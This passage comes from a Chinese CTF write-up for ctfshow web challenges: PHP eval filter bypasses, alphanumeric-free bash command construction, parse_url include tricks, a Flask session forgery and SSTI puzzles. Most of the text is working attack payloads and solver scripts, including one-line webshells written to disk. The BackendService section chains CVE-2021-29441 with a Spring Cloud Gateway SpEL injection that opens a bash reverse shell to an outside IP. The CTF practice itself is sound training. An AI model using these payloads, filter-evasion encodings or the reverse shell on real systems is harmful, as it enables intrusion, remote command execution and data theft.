ctf_show=%24_%3D((_%2F_)._)%5B0%5D%3B%24_%2B%2B%3B%24__%3D%24_.%24_%2B%2B%3B%24_%2B%2B%3B%24_%2B%2B%3B%24_%2B%2B%3B%24_%3D_.%24__.%24_.%2B%2B%24_%3B%24%24_%5B_%5D(%24%24_%5B1%5D)%3B&_=system&1=cat /f*
```

## RCE挑战4

```
<?php
//本题灵感来自研究Y4tacker佬在吃瓜杯投稿的shellme时想到的姿势，太棒啦~。
error_reporting(0);
highlight_file(__FILE__);

if (isset($_POST['ctf_show'])) {
    $ctfshow = $_POST['ctf_show'];
    if (is_string($ctfshow) && strlen($ctfshow) <= 84) {
        if (!preg_match("/[a-zA-Z1-9!'@#%^&*:{}\-<\?>\"|`~\\\\]/",$ctfshow)){
            eval($ctfshow);
        }else{
            echo("Are you hacking me AGAIN?");
        }
    }else{
        phpinfo();
    }
}
?>
```

可用字符为：

```
$ ( ) + , . / 0 ; = [ ] _
```

这里长度限制为84以下，和上一题比也就是多过滤了1，并且再一次限制了payload长度。不过我们上一题做的比较好，长度也才80，把那个1改成0这道题也能用了：

```
$_=((_/_).$_)[0]; //同上，取NAN的第一个字母N
$_++; //O
$__=$_.$_++; //这里进行了++的，所以$_等于P, $__=PO
$_++; // Q
$_++; // R
$_++; // S
$_=_.$__.$_.++$_; //这里也进行了++的，所以最后一位是T, $_ = _POST
$$_[_]($$_[0]); // $_POST[_]($_POST[0]);
```

直接POST拿flag的payload:

```
ctf_show=%24_%3D((_%2F_)._)%5B0%5D%3B%24_%2B%2B%3B%24__%3D%24_.%24_%2B%2B%3B%24_%2B%2B%3B%24_%2B%2B%3B%24_%2B%2B%3B%24_%3D_.%24__.%24_.%2B%2B%24_%3B%24%24_%5B_%5D(%24%24_%5B0%5D)%3B&_=system&0=cat /f*
```

## RCE挑战5

```
<?php
//本题灵感来自研究Y4tacker佬在吃瓜杯投稿的shellme时想到的姿势，太棒啦~。
error_reporting(0);
highlight_file(__FILE__);

if (isset($_POST['ctf_show'])) {
    $ctfshow = $_POST['ctf_show'];
    if (is_string($ctfshow) && strlen($ctfshow) <= 73) {
        if (!preg_match("/[a-zA-Z0-9!'@#%^&*:{}\-<\?>\"|`~\\\\]/",$ctfshow)){
            eval($ctfshow);
        }else{
            echo("Are you hacking me AGAIN?");
        }
    }else{
        phpinfo();
    }
}
?>
```

可用字符：

```
$ ( ) + , . / ; = [ ] _
```

比上一个题多过滤了0，而且长度限制在了73以内。看了下其他师傅的wp，发现了些神奇操作，首先对于取第一个字母N其实根本不需要用[0]，甚至也不需要[”==’$’]，其实数组下标使用未定义常量，php会warning，但是可以继续运行，并返回下标为0的字符：

![](./images/108.webp)

其次这里观察到phpinfo安装了一个扩展gettext，该扩展支持函数`_()` ,相当于`gettext()`，直接转化为字符串：

```
$_=_(_/_)[_];  //相当于gettext(0/0)[0],得到N
```

其次，这里其实可以用不可见字符代替变量名，比如用$%FA，出题人的73位预期解是：

```
<?php
$_=_(_/_)[_];//相当于gettext(0/0)[0],得到N
$_=++$_;//O
$%FA=_.++$_.$_;//_PO
$_++;$_++;//R
$%FA.=++$_.++$_;//_POST
$$_[_]($$_[%FA]);//$_POST[a]($_POST[_])
```

72位的解法：

```
<?php
$_=_(_._)[_];
$_++;
$%FA=$_.$_++; //这里为PO
$_++;$_++;
$_=_.$%FA.++$_.++$_;
$$_[_]($$_[%FA]);
```

62位的神仙解法：

```
<?PHP
$_=_(%FA.%FA)[_];//N  //本地使用就用(_._._)[_],或者安装了一个扩展gettext
$%FA=++$_;//O
$$%FA[$%FA=_.++$_.$%FA[$_++/$_++].++$_.++$_]($$%FA[_]); //$_POST[_POST]($_POST[_])
```

传payload的时候记得用burpsuite别直接用hackbar，因为hackbar会把传上去的东西进行了编码，我们的不可见字符就判定为三个字符了。这个解属于比较通用的，没用gettext，感觉一般服务器上也不会开那玩意儿吧，遇到一般的无字母数字webshell题这个解也够用了，我想用那个62字符的构造通用解发现(_/_._)[_]经常报错，不知道为啥。

```
ctf_show=$_=(_/_._)[_];$_%2b%2b;$%FA=$_.$_%2b%2b;$_%2b%2b;$_%2b%2b;$_=_.$%FA.%2b%2b$_.%2b%2b$_;$$_[_]($$_[%FA]);&_=system&%FA=cat /f*
```

如果[]被ban了就换{}，php里这俩可以混用，如果这两个都被ban了骚年还是换其他方法做吧

```
ctf_show=$_=(_/_._){_};$_%2b%2b;$%FA=$_.$_%2b%2b;$_%2b%2b;$_%2b%2b;$_=_.$%FA.%2b%2b$_.%2b%2b$_;$$_{_}($$_{%FA});&_=passthru&%FA=cat /f*
```

# 极限命令执行

## 极限命令执行1

```
 <?php
//本题灵感来自研究一直没做出来的某赛某题时想到的姿势，太棒啦~。
//flag在根目录flag里，或者直接运行根目录getflag

error_reporting(0);
highlight_file(__FILE__);

if (isset($_POST['ctf_show'])) {
    $ctfshow = $_POST['ctf_show'];
    if (!preg_match("/[b-zA-Z_@#%^&*:{}\-\+<>\"|`;\[\]]/",$ctfshow)){
            system($ctfshow);
        }else{
            echo("????????");
        }
}
?>
```

可用字符：

```
 ! $ ' ( ) , . / 0 1 2 3 4 5 6 7 8 9 = ? \ a ~
```

可以用数字和字母a，我们不难联想到p牛博客里提到的用?通配符通配未知字母以此来执行这个getflag，payload:

```
ctf_show=/?????a?
```

## 极限命令执行2

```
 <?php
//本题灵感来自研究一直没做出来的某赛某题时想到的姿势，太棒啦~。
//flag在根目录flag里，或者直接运行根目录getflag

error_reporting(0);
highlight_file(__FILE__);
include "check.php";

if (isset($_POST['ctf_show'])) {
    $ctfshow = $_POST['ctf_show'];
    check($ctfshow);
    system($ctfshow);
}
?>
```

check.php过滤的字符未知，我们手动fuzz一下，可用字符少了?，通配符这条路不行了，这里可以用另一种方法，我们可以用$’\xxx’的方式执行命令，其中xxx是ascii字母的8进制值，比如用$’\154\163’代替ls：

![](./images/109.webp)

因此只要用八进制代替一下`/getflag`即可，payload:

```
ctf_show=$'\57\147\145\164\146\154\141\147'
```

## 极限命令执行3

```
 <?php
//本题灵感来自研究一直没做出来的某赛某题时想到的姿势，太棒啦~。
//flag在根目录flag里

error_reporting(0);
highlight_file(__FILE__);
include "check.php";

if (isset($_POST['ctf_show'])) {
    $ctfshow = $_POST['ctf_show'];
    check($ctfshow);
    system($ctfshow);
}
?>
```

这里禁用了除了`01`以外的数字。

补充一个知识，在linux里我们可以用”进制#数字”来表示十进制的数字，也就是说我可以用”2#100″可以表达4：

![](./images/110.webp)

因此这里的想法也就很明显了，就是用这种形式的二进制数字构造像上面一样的字母八进制，因此ls就是$(($((1<<1))#10011010))和$(($((1<<1))#10100011))，理论上我们可以用`$\'\\$(($((1<<1))#10011010))\\$(($((1<<1))#10100011))\'`执行ls命令，事实却是不行：

![](./images/111.webp)

原因是这种套娃linux默认只解析一层，想让它再次把$’\154\163’解析成ls我们可以用一个bash语法：command [args] <<<[“]$word[“]；也就是说在我们的命令前加bash<<<即可执行，那么用什么表示bash呢这里又不能用字母，看我发的那篇无字母数字rce黑魔法就知道有个神奇的shell脚本变量$0可以表示脚本本身的名字，而这里也就是bash，所以我们改造一下我们的命令，变成：`bash<<<$\'\\$(($((1<<1))#10011010))\\$(($((1<<1))#10100011))\'` 即可成功执行：

![](./images/112.webp)

不过这种执行方法有个缺点，因为他会把整个字符串整体当做命令执行，因此如果我们想执行cat /flag它会认为”cat /flag”这个整体是一个命令，而不是cat是命令，/flag是目标，最后导致执行失败

![](./images/113.webp)

但这样还是有解决途径的，我们可以通过两次here-strings的方法来解析复杂的带参数命令`cat /flag`：

```
ctf_show=$0<<<$0\<\<\<\$\'\\$(($((1<<1))#10001111))\\$(($((1<<1))#10001101))\\$(($((1<<1))#10100100))\\$(($((1<<1))#101000))\\$(($((1<<1))#111001))\\$(($((1<<1))#10010010))\\$(($((1<<1))#10011010))\\$(($((1<<1))#10001101))\\$(($((1<<1))#10010011))\'
```

具体原理我也没怎么懂，感觉就是加了一句$0\<\<\<，再分享一个g4_simon师傅的脚本：

```
import requests

#level3

url="http://15a309e4-9e6d-4a18-8767-7be0a1efdfa9.challenge.ctf.show/"

cmd='cat /flag'

payload='$0<<<$0\\<\\<\\<\\$\\\''
for c in cmd:
        payload+=f'\\\\$(($((1<<1))#{bin(int(oct(ord(c))[2:]))[2:]}))'

payload+='\\\''

r=requests.post(url,data={"ctf_show":payload,})
print(r.text)
```

## 极限命令执行4

```
 <?php
//本题灵感来自研究一直没做出来的某赛某题时想到的姿势，太棒啦~。
//flag在根目录flag里

error_reporting(0);
highlight_file(__FILE__);
include "check.php";

if (isset($_POST['ctf_show'])) {
    $ctfshow = $_POST['ctf_show'];
    check($ctfshow);
    system($ctfshow);
}
?>
```

这个题多过滤了1，但这也挺好解决的，我那篇无字母数字rce黑魔法也提到过一个神奇的脚本变量，那就是$#，他表示#后的字符数：

![](./images/114.webp)

所以用${##}代替上文中的1即可：

```
ctf_show=$0<<<$0\<\<\<\$\'\\$(($((${##}<<${##}))#${##}000${##}${##}${##}${##}))\\$(($((${##}<<${##}))#${##}000${##}${##}0${##}))\\$(($((${##}<<${##}))#${##}0${##}00${##}00))\\$(($((${##}<<${##}))#${##}0${##}000))\\$(($((${##}<<${##}))#${##}${##}${##}00${##}))\\$(($((${##}<<${##}))#${##}00${##}00${##}0))\\$(($((${##}<<${##}))#${##}00${##}${##}0${##}0))\\$(($((${##}<<${##}))#${##}000${##}${##}0${##}))\\$(($((${##}<<${##}))#${##}00${##}00${##}${##}))\'
```

## 极限命令执行5

```
 <?php
//本题灵感来自研究一直没做出来的某赛某题时想到的姿势，太棒啦~。
//flag在根目录flag里

error_reporting(0);
highlight_file(__FILE__);
include "check.php";

if (isset($_POST['ctf_show'])) {
    $ctfshow = $_POST['ctf_show'];
    check($ctfshow);
    system($ctfshow);
}
?>
```

做到这里的时候经过研究我写了[利用shell脚本变量构造无字母数字命令](https://xz.aliyun.com/t/12242)，提出了几种无字母数字命令构造方法以及脚本，但抽象的是我试了之后发现这些payload这里没法打，为什么呢，我们看到出题人的描述：

![](./images/115.webp)

没错，g4师傅出题的时候发现${!?}或者${!#}在php里没法构造bash所以放弃了构造，最后把这两个都ban了。。。

所以让我们来学习官方解吧，用取反做的：

![](./images/116.webp)

```
ctf_show=__=$(())%26%26${!__}<<<${!__}\<\<\<\$\'\\$((~$(($((~$(())))$((~$(())))))))$((~$(($((~$(())))$((~$(())))$((~$(())))$((~$(())))$((~$(())))))))$((~$(($((~$(())))$((~$(())))$((~$(())))$((~$(())))))))\\$((~$(($((~$(())))$((~$(())))))))$((~$(($((~$(())))$((~$(())))$((~$(())))$((~$(())))$((~$(())))))))$((~$(($((~$(())))$((~$(())))))))\\$((~$(($((~$(())))$((~$(())))))))$((~$(($((~$(())))$((~$(())))$((~$(())))$((~$(())))$((~$(())))$((~$(())))$((~$(())))))))$((~$(($((~$(())))$((~$(())))$((~$(())))$((~$(())))$((~$(())))))))\\$((~$(($((~$(())))$((~$(())))$((~$(())))$((~$(())))$((~$(())))))))$(())\\$((~$(($((~$(())))$((~$(())))$((~$(())))$((~$(())))$((~$(())))$((~$(())))))))$((~$(($((~$(())))$((~$(())))$((~$(())))$((~$(())))$((~$(())))$((~$(())))$((~$(())))$((~$(())))))))\\$((~$(($((~$(())))$((~$(())))))))$((~$(($((~$(())))$((~$(())))$((~$(())))$((~$(())))$((~$(())))))))$((~$(($((~$(())))$((~$(())))$((~$(())))$((~$(())))$((~$(())))$((~$(())))$((~$(())))))))\\$((~$(($((~$(())))$((~$(())))))))$((~$(($((~$(())))$((~$(())))$((~$(())))$((~$(())))$((~$(())))$((~$(())))))))$((~$(($((~$(())))$((~$(())))$((~$(())))$((~$(())))$((~$(())))))))\\$((~$(($((~$(())))$((~$(())))))))$((~$(($((~$(())))$((~$(())))$((~$(())))$((~$(())))$((~$(())))))))$((~$(($((~$(())))$((~$(())))))))\\$((~$(($((~$(())))$((~$(())))))))$((~$(($((~$(())))$((~$(())))$((~$(())))$((~$(())))$((~$(())))))))$((~$(($((~$(())))$((~$(())))$((~$(())))$((~$(())))$((~$(())))$((~$(())))$((~$(())))$((~$(())))))))\'
```

```
#level5
import requests
url="http://15a309e4-9e6d-4a18-8767-7be0a1efdfa9.challenge.ctf.show/"
cmd='cat /flag'

r = {}

x='$((~$(())))'#-1

for i in range(1,9):
        r[i]='$((~$(('+x
        for j in range(i):
                r[i]+=x
        r[i]+='))))'

r[0]='$(())'

payload='__=$(())&&${!__}<<<${!__}\\<\\<\\<\\$\\\''
for c in cmd:
        payload+='\\\\'
        for i in oct(ord(c))[2:]:
                payload+=r[int(i)]

payload+='\\\''

r=requests.post(url,data={"ctf_show":payload,})
print(r.text)
```

# PARSE_URL

## 第一关

```
<?php

$data = parse_url($_GET['u']);

eval($data['host']);
```

取的是$data[‘host’]，也就是域名，其实你也可以直接var_dump($data);看看都是什么参数代表什么意思，先在本地搭个环境，调试好自己的payload，最后我的payload:

```
?u=http://@eval($_POST[1]);
POST:1=system("cat /*f*");
```

这样取的域名就是@eval($_POST[1]);，直接写入源码里相当于一句话木马了

![](./images/117.webp)

## 第二关

```
 <?php

$data = parse_url($_GET['u']);

include $data['host'].$data['path'];
```

这里include包含了$data[‘host’].$data[‘path’]，也就是域名加路径，我比赛的时候想包含日志一直没包含成功，然后用第一题去看了下发现日志没启用，所以这里我们可以包含伪协议，比如include php://input，这样就会把我们post的数据直接写入源码里，然后post一个<?php system(“cat /*f*”);即可拿到flag。

我尝试的时候发现，首先，因为.$data[‘path’];，而路径里肯定是有/的，所以想要构造php://input传入的url肯定是url//input这种形式，然后就是这个:，因为一个:会被识别成端口号，你用两个:比如http://php::得到的$data[‘host’]就是php:，所以两相结合即可，最后payload:

```
/?u=http://php:://input
POST:<?php system("cat /*f*");
```

![](./images/118.webp)

## 第三关

```
<?php
$data = parse_url($_GET['u']);

include $data['scheme'].$data['path'];
```

$data[‘scheme’]是协议的意思，也就是比如http://，所以这次就是包含协议+路径，思路还是和上次一样构造php://input，把协议换成php:://就行了，取的就是php:

```
/?u=php:://input
POST <?php system("cat /*f*");
```

![](./images/119.webp)

## 第四关

```
<?php

$data = parse_url($_GET['u']);

system($data['host']);
```

最简单的一集，直接执行域名的值，域名里不能有/，而flag在根目录，怎么办呢，我之前写过一个[CTF里读取文件相关知识点总结](https://fushuling.com/index.phphttps://fushuling-1309926051.cos.ap-shanghai.myqcloud.com/2023/04/14/ctf%e9%87%8c%e8%af%bb%e5%8f%96%e6%96%87%e4%bb%b6%e7%9b%b8%e5%85%b3%e7%9f%a5%e8%af%86%e7%82%b9%e6%80%bb%e7%bb%93/)，里面提到过用${PATH:0:1}代替/的原理以及变种，所以直接执行即可，payload:

```
?u=https://cat ${PATH:0:1}*f*:
```

![](./images/120.webp)

至于为什么最后有一个:，还是和之前一样，url取值的话会把最后一个:后面的值当端口号，所以我们多加一个:放在最后就可以控制前面的值了

## 第五关

```
 <?php
extract(parse_url($_GET['u']));
include $$$$$$host;
```

extract() 函数会把数组中把变量导入到当前的符号表中，比如

```
<?php $a = 'Original';
$my_array = array("a" => "Cat","b" => "Dog", "c" => "Horse");
extract($my_array);
echo "\$a = $a;
\$b = $b;
\$c = $c";
?>
```

输出

```
$a = Cat;
$b = Dog;
$c = Horse
```

经过parse_url($_GET[‘u’])处理之后我们url的各个参数其实本来也就变得像数组一样，所以我们现在只需要控制各个参数的值使最后解析出来的$$$$$$host为php://input，做这个题的时候我本地调试了蛮久的，我的测试代码是：

```
<?php
highlight_file(__FILE__);

$url_array = parse_url($_GET['u']);#传入?u=query://pass:scheme@user/?fragment%23php://input
var_dump($url_array);
extract($url_array);

echo "<br>";

echo "\$host:".$host;
echo "<br>";
echo "\$\$host:".$$host;
echo "<br>";
echo "\$\$\$host:".$$$host;
echo "<br>";
echo "\$\$\$\$host:".$$$$host;
echo "<br>";
echo "\$\$\$\$\$host:".$$$$$host;
echo "<br>";
echo "\$\$\$\$\$\$host:".$$$$$$host;
// include $$$$$$host;
/*输出：
array(7) { ["scheme"]=> string(5) "query" ["host"]=> string(4) "user" ["user"]=> string(4) "pass" ["pass"]=> string(6) "scheme" ["path"]=> string(1) "/" ["query"]=> string(8) "fragment" ["fragment"]=> string(11) "php://input" }
$host:user
$$host:pass
$$$host:scheme
$$$$host:query
$$$$$host:fragment
$$$$$$host:php://input */
```

所以用不同参数名慢慢构造就行了，因为fragment是最可控的，完全没有啥限制，所以我最后就让[“query”]=> string(8) “fragment”，这样$$query就会解析出来$fragment的值，前面几个参数的作用也就是互相跳转互相解析直到最后跳转到fragment，最后payload：

```
/?u=query://pass:scheme@user/?fragment%23php://input
POST: <?php system("cat /*f*");?>
```

![](./images/121.webp)

## 第六关

```
<?php
$data = parse_url($_GET['u']);

file_put_contents($data['path'], $data['host']);
```

url里如果出现了?会被直接分隔掉，被视作请求参数，而我们能写入的内容只有$data[‘host’]，也就是域名那个位置的，所以我们可以想到不用问号的一句话木马，用<script>脚本写，最后poc:

```
?u=http://<script language="php">system('ls ${PWD::1}*f*');:/var/www/html/1.php
```

也就是把命令写到网站目录里的1.php去，然后编一下码：

```
/?u=http://%3Cscript%20language=%22php%22%3Esystem('cat%20$%7BPWD::1%7D*f*');:/var/www/html/1.php
```

然后访问1.php即可拿到flag

# CISCN国赛

## Unzip

[CISCN初赛 by NotEnoughEffort](https://fushuling.com/index.phphttps://fushuling-1309926051.cos.ap-shanghai.myqcloud.com/2023/05/28/ciscn%e5%88%9d%e8%b5%9b-by-notenougheffort/)

## go_session

[CISCN初赛 by NotEnoughEffort](https://fushuling.com/index.phphttps://fushuling-1309926051.cos.ap-shanghai.myqcloud.com/2023/05/28/ciscn%e5%88%9d%e8%b5%9b-by-notenougheffort/)

## BackendService

在ctfshow上再复现一下

先打一个CVE-2021-29441添加账户

```
POST /v1/auth/users?username=crow&password=crow HTTP/1.1
Host: 1a3e225d-bc43-47db-9b36-81e561dd5b2c.challenge.ctf.show
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:109.0) Gecko/20100101 Firefox/113.0
Accept: application/json, text/plain, */*
Accept-Language: zh-CN,zh;q=0.8,zh-TW;q=0.7,zh-HK;q=0.5,en-US;q=0.3,en;q=0.2
Accept-Encoding: gzip, deflate
Content-Type: application/x-www-form-urlencoded
Content-Length: 0
Origin: http://1a3e225d-bc43-47db-9b36-81e561dd5b2c.challenge.ctf.show
Connection: close
Referer: http://1a3e225d-bc43-47db-9b36-81e561dd5b2c.challenge.ctf.show/
Cookie: _ga=GA1.2.178448525.1671190440
```

用这个账号和密码登录进去。查看jar里内网服务器的配置(直接解压)

![](./images/122.webp)

可以看到ctfshow上的环境是和国赛当时的环境不一样的，这里的name必须为backcfg，配置的格式必须为yaml，照着我这个来就行，添加一条配置：

![](./images/123.webp)

```
{
    "id": "aaa",
    "order": 0,
    "predicates": [
      {
        "args": {
          "_genkey_0": "/test/**"
        },
        "name": "Path"
      }
    ],"filters": [
{
    "name": "AddResponseHeader",
    "args": {
"name":"result","value": "#{new java.lang.String(T(org.springframework.util.StreamUtils).copyToByteArray(T(java.lang.Runtime).getRuntime().exec(new String[]{'bash','-c','bash -i >& /dev/tcp/43.153.175.155/9383 0>&1'}).getInputStream())).replaceAll(\"\n\",\"\").replaceAll(\"\r\",\"\")}"}
  }],
    "uri": "http://example.com"
  }
```

![](./images/124.webp)

# 菜狗杯

## web签到

```
<?php

error_reporting(0);
highlight_file(__FILE__);

eval($_REQUEST[$_GET[$_POST[$_COOKIE['CTFshow-QQ群:']]]][6][0][7][5][8][0][9][4][4]);
```

让cookie中”CTFshow-QQ群:”的值等于a，这样接收到的$_COOKIE[‘CTFshow-QQ群:’]就等效于a，代码执行的就是：

```
eval($_REQUEST[$_GET[$_POST[a]]][6][0][7][5][8][0][9][4][4]);
```

用post传一个a=b，这样$_POST[a]就等效于b，代码执行的就是：

```
eval($_REQUEST[$_GET[b]][6][0][7][5][8][0][9][4][4]);
```

用get传一个b=c，这样$_GET[b]就等效于c，代码执行的就是：

```
eval($_REQUEST[c][6][0][7][5][8][0][9][4][4]);
```

对于$_REQUEST[c][6][0][7][5][8][0][9][4][4]，$_REQUEST可以用任何一种方式请求，我们这里采用post方法上传。而c为数组，$_REQUEST请求中传入的值是取的C数组中ID键为[6][0][7][5][8][0][9][4][4]的值，因此可以给C数组中的这些键直接赋值：c[6][0][7][5][8][0][9][4][4]= system(‘ls /’);

然后注意一下对”群”字进行编码，不然bp没法识别，然后就可以执行命令了：

```
/?b=c
Cookie:CTFshow-QQ%E7%BE%A4:=a
a=b&c[6][0][7][5][8][0][9][4][4]=system('ls /');
```

![](./images/125.webp)

然后system(‘cat /f*’);即可

## web2 c0me_t0_s1gn

![](./images/126.webp)

![](./images/127.webp)

## 我的眼里只有$

有趣的一道题

```
<?php
error_reporting(0);
extract($_POST);
eval($$$$$$$$$$$$$$$$$$$$$$$$$$$$$$$$$$$$_);
highlight_file(__FILE__);
```

对于extract函数，我们post传入`_=a`那么`$_=a`，如果在post传入`a=b`那么`$$_=b`，以此照推，最后一个就是我们执行命令。

```
import string
s = string.ascii_letters
t='_=a&'
code='system("cat /f*");'
for i in range(35):
    t+=s[i]+"="+s[i+1]+'&'

t+=s[i]+'='+code
print(t)
#_=a&a=b&b=c&c=d&d=e&e=f&f=g&g=h&h=i&i=j&j=k&k=l&l=m&m=n&n=o&o=p&p=q&q=r&r=s&s=t&t=u&u=v&v=w&w=x&x=y&y=z&z=A&A=B&B=C&C=D&D=E&E=F&F=G&G=H&H=I&I=J&I=system("cat /f*");
```

![](./images/128.webp)

## 抽老婆

![](./images/129.webp)

下载老婆处存在一个任意文件下载

```
from flask import *
import os
import random
from flag import flag

#初始化全局变量
app = Flask(__name__)
app.config['SECRET_KEY'] = 'tanji_is_A_boy_Yooooooooooooooooooooo!'

@app.route('/', methods=['GET'])
def index():
    return render_template('index.html')

@app.route('/getwifi', methods=['GET'])
def getwifi():
    session['isadmin']=False
    wifi=random.choice(os.listdir('static/img'))
    session['current_wifi']=wifi
    return render_template('getwifi.html',wifi=wifi)

@app.route('/download', methods=['GET'])
def source():
    filename=request.args.get('file')
    if 'flag' in filename:
        return jsonify({"msg":"你想干什么？"})
    else:
        return send_file('static/img/'+filename,as_attachment=True)

@app.route('/secret_path_U_never_know',methods=['GET'])
def getflag():
    if session['isadmin']:
        return jsonify({"msg":flag})
    else:
        return jsonify({"msg":"你怎么知道这个路径的？不过还好我有身份验证"})

if __name__ == '__main__':
    app.run(host='0.0.0.0',port=80,debug=True)
```

可以看到我们需要伪造身份前往/secret_path_U_never_know，下个[工具](https://github.com/noraj/flask-session-cookie-manager)伪造下

```
python3 flask_session_cookie_manager3.py encode -t "{'isadmin':True}" -s "tanji_is_A_boy_Yooooooooooooooooooooo\!"
#eyJpc2FkbWluIjp0cnVlfQ.Y5x4EA.mp5viAKszMXpwwwZhEWzsP0KAXI
```

![](./images/130.webp)

![](./images/131.webp)

## 一言既出

```
<?php
highlight_file(__FILE__);
include "flag.php";
if (isset($_GET['num'])){
    if ($_GET['num'] == 114514){
        assert("intval($_GET[num])==1919810") or die("一言既出，驷马难追!");
        echo $flag;
    }
}
```

因为是弱比较，所以可以用：?num=114514+1805296，编码后也就是?num=114514%2B1805296

但又因assert函数跟eval函数类似，能够执行php，所以直接闭合也行

```
?num=114514);//
?num=114514)==1 or system('ls');#
编码一下：?num=114514)==1%20or%20system('ls')%3B%23
```

## 驷马难追

```
<?php
highlight_file(__FILE__);
include "flag.php";
if (isset($_GET['num'])){
     if ($_GET['num'] == 114514 && check($_GET['num'])){
              assert("intval($_GET[num])==1919810") or die("一言既出，驷马难追!");
              echo $flag;
     }
}

function check($str){
  return !preg_match("/[a-z]|\;|\(|\)/",$str);
}
```

```
?num=114514%2b1805296
```

## TapTapTap

![](./images/132.webp)

![](./images/133.webp)

![](./images/134.webp)

感觉和web没啥关

## Webshell

```
<?php
    error_reporting(0);

    class Webshell {
        public $cmd = 'echo "Hello World!"';

        public function __construct() {
            $this->init();
        }

        public function init() {
            if (!preg_match('/flag/i', $this->cmd)) {
                $this->exec($this->cmd);
            }
        }

        public function exec($cmd) {
            $result = shell_exec($cmd);
            echo $result;
        }
    }

    if(isset($_GET['cmd'])) {
        $serializecmd = $_GET['cmd'];
        $unserializecmd = unserialize($serializecmd);
        $unserializecmd->init();
    }
    else {
        highlight_file(__FILE__);
    }

?>
```

```
<?php
class Webshell {
public $cmd = 'cat *';
}
$a=new Webshell();
echo serialize($a);
?>
#O:8:"Webshell":1:{s:3:"cmd";s:5:"cat *";}
```

![](./images/135.webp)

## 化零为整

```
<?php

highlight_file(__FILE__);
include "flag.php";

$result='';

for ($i=1;$i<=count($_GET);$i++){
    if (strlen($_GET[$i])>1){
        die("你太长了！！");
        }
    else{
    $result=$result.$_GET[$i];
    }
}

if ($result ==="大牛"){
    echo $flag;
}
```

```
?1=%E5&2=%A4&3=%A7&4=%E7&5=%89&6=%9B
```

原理很简单，”大牛” = “%E5%A4%A7%E7%89%9B”，而我们传入的字符长度不能大于一，所以拆开拼成“大牛“即可

## 无一幸免

```
<?php
include "flag.php";
highlight_file(__FILE__);

if (isset($_GET['0'])){
    $arr[$_GET['0']]=1;
    if ($arr[]=1){
        die($flag);
    }
    else{
        die("nonono!");
    }
}
```

```
?0=0
```

不知道考点是啥

## 传说之下（雾）

![](./images/136.webp)

## 算力超群

一眼ssti

![](./images/137.webp)

```
/_calculate?number1=&operator=&number2=__import__(%27os%27).popen(%27cat%20/f*%27).read()
```

## 算力升级

```
import gmpy2
s = " __import__('os').popen('cat /flag').read()"

payload = "gmpy2.__builtins__['erf'[0]+'div'[2]+'ai'[0]+'lcm'[0]]("

for i in s:
    if i not in "/'(). ":
        temp_index = 0   # 定义临时下标
        temp_string = ''  # 定义临时字符串
        for j in dir(gmpy2):
            if j.find(i) >= 0:
                temp_string = j
                temp_index = j.find(i)
        payload += f'"{temp_string}"[{temp_index}]+'
    else:
        payload += f'"{i}"+'

payload = payload[:-1]+')'   # 最后一位是个+号，要给去掉

print(payload)
#gmpy2.__builtins__['erf'[0]+'div'[2]+'ai'[0]+'lcm'[0]](" "+"xbit_mask"[4]+"xbit_mask"[4]+"xbit_mask"[2]+"xmpz"[1]+"xmpz"[2]+"zero"[3]+"zero"[2]+"zeta"[2]+"xbit_mask"[4]+"xbit_mask"[4]+"("+"'"+"zero"[3]+"xbit_mask"[7]+"'"+")"+"."+"xmpz"[2]+"zero"[3]+"xmpz"[2]+"zeta"[1]+"yn"[1]+"("+"'"+"unpack"[4]+"zeta"[3]+"zeta"[2]+" "+"/"+"root_of_unity"[6]+"rint_floor"[6]+"zeta"[3]+"sign"[2]+"'"+")"+"."+"zero"[2]+"zeta"[1]+"zeta"[3]+"t_mod_2exp"[4]+"("+")")
```

![](./images/138.webp)

## easyPytHon_P

```
from flask import request
cmd: str = request.form.get('cmd')
param: str = request.form.get('param')
# ------------------------------------- Don't modify ↑ them ↑! But you can write your code ↓
import subprocess, os
if cmd is not None and param is not None:
    try:
        tVar = subprocess.run([cmd[:3], param, __file__], cwd=os.getcwd(), timeout=5)
        print('Done!')
    except subprocess.TimeoutExpired:
        print('Timeout!')
    except:
        print('Error!')
else:
    print('No Flag!')
```

关键在于

```
tVar = subprocess.run([cmd[:3], param, __file__], cwd=os.getcwd(), timeout=5)
```

作用就是对当前目录执行[cmd[:3], param, __file__]，其中cmd半可控，param可控_file_是个固定值。

![](./images/139.webp)

这样就可以执行ls /

故cmd=awk&param=system(“cat *”)即可

![](./images/140.webp)

或者也可以先

```
cmd=ls&param=.  #.是当前目录
```

再

```
cmd=cat&param=flag.txt
```

![](./images/141.webp)

## 遍地飘零

```
<?php
include "flag.php";
highlight_file(__FILE__);

$zeros="000000000000000000000000000000";

foreach($_GET as $key => $value){
    $$key=$$value;
}

if ($flag=="000000000000000000000000000000"){
    echo "好多零";
}else{
    echo "没有零，仔细看看输入有什么问题吧";
    var_dump($_GET);
}
```

```
?_GET=flag
```

没找到考点

## 茶歇区

考点是整形溢出，php无法计算太大的数，`999999999999999999`太多了

![](./images/142.webp)

`3446744073709551616`差不多，拿到flag了

![](./images/143.webp)

## 小舔田？

```
<?php
include "flag.php";
highlight_file(__FILE__);

class Moon{
    public $name="月亮";
    public function __toString(){
        return $this->name;
    }

    public function __wakeup(){
        echo "我是".$this->name."快来赏我";
    }
}

class Ion_Fan_Princess{
    public $nickname="牛夫人";

    public function call(){
        global $flag;
        if ($this->nickname=="小甜甜"){
            echo $flag;
        }else{
            echo "以前陪我看月亮的时候，叫人家小甜甜！现在新人胜旧人，叫人家".$this->nickname."。\n";
            echo "你以为我这么辛苦来这里真的是为了这条臭牛吗?是为了你这个没良心的臭猴子啊!\n";
        }
    }

    public function __toString(){
        $this->call();
        return "\t\t\t\t\t\t\t\t\t\t----".$this->nickname;
    }
}

if (isset($_GET['code'])){
    unserialize($_GET['code']);

}else{
    $a=new Ion_Fan_Princess();
    echo $a;
}
```

简单的批爆，好久没见过这么淳朴的pop题了：

```
Moon::__wakeup()
↓↓↓
Ion_Fan_Princess::__toString()
↓↓↓
Ion_Fan_Princess::call()
```

```
<?php
class Moon{
        public $name;
}
class Ion_Fan_Princess{
        public $nickname="小甜甜";
}
$a=new Moon();
$a->name=new Ion_Fan_Princess();
echo urlencode(serialize($a));
#?code=O%3A4%3A%22Moon%22%3A1%3A%7Bs%3A4%3A%22name%22%3BO%3A16%3A%22Ion_Fan_Princess%22%3A1%3A%7Bs%3A8%3A%22nickname%22%3Bs%3A9%3A%22%E5%B0%8F%E7%94%9C%E7%94%9C%22%3B%7D%7D
```

## LSB探姬

```
# !/usr/bin/env python
# -*-coding:utf-8 -*-
"""
# File       : app.py
